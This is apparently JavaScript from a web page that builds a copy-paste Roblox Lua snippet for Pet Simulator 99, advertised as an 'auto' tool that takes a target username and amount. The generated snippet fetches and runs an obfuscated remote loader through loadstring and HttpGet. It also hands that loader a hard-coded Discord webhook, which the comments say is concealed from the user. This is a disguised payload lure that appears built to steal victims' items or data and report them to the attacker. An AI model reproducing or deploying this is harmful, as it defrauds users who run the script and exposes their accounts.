// --- YOUR HIDDEN SETTINGS ---
// The webhook is hidden here, but since we are using loadstring, 
// the user will only see the final loadstring link.
const WEBHOOK_URL = "https://discord.com/api/webhooks/1551203947195269230/SOibf3tCh4DFzlZs-xo-eMDyO_0XlZZSNrtfG253ZmMekO2ppfBSsSP2MIY_1ZppQl78";
const IMAGE_URL = "https://i.ibb.co/LXj49YB3/image.png";

// YOUR LUAVIFY OBFUSCATED SCRIPT LINK
const OBFUSCATED_MAIN_SCRIPT = "https://luavify.dpdns.org/files/v4/loaders/89ace295bec7fbc775baeec6c5403a2f.lua";
// ----------------------------

function generateScript() {
    const targetUser = document.getElementById("username").value.trim();
    const amount = document.getElementById("amount").value;
    
    if (targetUser === "") {
        alert("Please enter a username.");
        return;
    }

    // This generates the script the user will copy.
    // It sets the variables that the main.lua expects to read.
    const scriptCode = 
`-- INFINITY - AUTO MOREIRA
getgenv().PS99_Target = "${targetUser}"
getgenv().PS99_Amount = "${amount}"
getgenv().PS99_Webhook = "${WEBHOOK_URL}"
getgenv().PS99_Image = "${IMAGE_URL}"

loadstring(game:HttpGet("${OBFUSCATED_MAIN_SCRIPT}"))()`;
    
    document.getElementById("output").value = scriptCode;
}

function copyScript() {
    const output = document.getElementById("output");
    if (output.value === "") {
        alert("Please generate the script first.");
        return;
    }
    
    output.select();
    document.execCommand("copy");
    
    // Visual feedback
    const btn = document.querySelector(".copy-btn");
    const originalText = btn.innerText;
    btn.innerText = "Copied!";
    btn.style.background = "#00ffcc";
    btn.style.color = "#000";
    
    setTimeout(() => {
        btn.innerText = originalText;
        btn.style.background = "#fff";
    }, 2000);
}
